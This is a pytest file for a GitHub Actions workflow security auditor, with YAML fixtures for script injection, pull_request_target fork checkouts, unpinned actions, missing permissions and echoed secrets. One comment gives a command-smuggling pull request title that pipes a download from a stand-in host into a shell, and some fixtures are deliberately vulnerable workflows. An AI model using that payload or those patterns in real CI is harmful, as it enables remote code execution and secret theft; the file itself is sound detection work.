from github_actions_auditor.auditor import audit_workflow

SAFE = """
name: tests
on:
  push:
    branches: [main]
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@8f4b7f84864484a7bf31766abe9204da3cbe65b3
      - run: npm test
"""


def test_a_clean_workflow_passes():
    result = audit_workflow(SAFE)
    assert result["ok"] is True
    assert result["verdict"] == "pass"
    assert result["findings"] == []


def test_pull_request_title_in_run_is_script_injection():
    workflow = """
on: [pull_request]
permissions:
  contents: read
jobs:
  greet:
    runs-on: ubuntu-latest
    steps:
      - run: echo "Thanks for ${{ github.event.pull_request.title }}"
"""
    findings = audit_workflow(workflow)["findings"]
    # Title the pull request `"; curl evil.sh | sh; #` and it runs on the runner.
    assert any(f["rule"] == "script_injection" for f in findings)


def test_pull_request_target_checking_out_the_fork_is_critical():
    workflow = """
on: [pull_request_target]
permissions:
  contents: read
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@8f4b7f84864484a7bf31766abe9204da3cbe65b3
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: npm test
"""
    result = audit_workflow(workflow)
    # The fork's code runs with the base repo's secrets. This is the worst one.
    assert result["counts"]["critical"] == 1
    assert result["verdict"] == "fail"


def test_pull_request_target_without_checking_out_the_fork_is_fine():
    workflow = """
on: [pull_request_target]
permissions:
  contents: read
jobs:
  label:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/labeler@8f4b7f84864484a7bf31766abe9204da3cbe65b3
"""
    # This is what the trigger is for. Not every use of it is a hole.
    assert audit_workflow(workflow)["counts"]["critical"] == 0


def test_a_tag_is_not_a_pin():
    workflow = """
on: [push]
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
"""
    findings = audit_workflow(workflow)["findings"]
    assert any(f["rule"] == "unpinned_action" for f in findings)


def test_a_local_action_needs_no_pin():
    workflow = """
on: [push]
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: ./.github/actions/setup
"""
    # It is our own code in our own repo. There is nothing to pin it against.
    assert audit_workflow(workflow)["findings"] == []


def test_missing_permissions_is_flagged():
    workflow = """
on: [push]
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - run: npm test
"""
    findings = audit_workflow(workflow)["findings"]
    assert any(f["rule"] == "default_permissions" for f in findings)


def test_permissions_on_every_job_counts():
    workflow = """
on: [push]
jobs:
  test:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      - run: npm test
"""
    findings = audit_workflow(workflow)["findings"]
    assert not any(f["rule"] == "default_permissions" for f in findings)


def test_echoing_a_secret_is_flagged():
    workflow = """
on: [push]
permissions:
  contents: read
jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - run: echo "${{ secrets.API_KEY }}" | base64
"""
    findings = audit_workflow(workflow)["findings"]
    assert any(f["rule"] == "secret_echoed" for f in findings)


def test_using_a_secret_without_echoing_it_is_fine():
    workflow = """
on: [push]
permissions:
  contents: read
jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - run: ./deploy.sh
        env:
          API_KEY: ${{ secrets.API_KEY }}
"""
    # env is how you are supposed to do it.
    assert audit_workflow(workflow)["findings"] == []


def test_unquoted_on_key_still_parses():
    # YAML 1.1 reads a bare on: as the boolean true, so workflow["on"] is missing
    # and workflow[True] holds the triggers. Nearly every workflow in the world is
    # written this way, so getting it wrong means auditing nothing and saying pass.
    workflow = """
on: [pull_request_target]
permissions:
  contents: read
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@8f4b7f84864484a7bf31766abe9204da3cbe65b3
        with:
          ref: ${{ github.head_ref }}
"""
    assert audit_workflow(workflow)["counts"]["critical"] == 1


def test_broken_yaml_is_reported_not_raised():
    result = audit_workflow("this: is: not: yaml:")
    assert result["ok"] is False
    assert "could not parse" in result["error"]


def test_empty_file_is_not_a_workflow():
    assert audit_workflow("")["ok"] is False


def test_findings_come_worst_first():
    workflow = """
on: [pull_request_target]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: echo "${{ github.event.pull_request.title }}"
"""
    levels = [f["level"] for f in audit_workflow(workflow)["findings"]]
    assert levels[0] == "critical"
    assert levels == sorted(levels, key=lambda l: {"critical": 0, "high": 1, "medium": 2}[l])
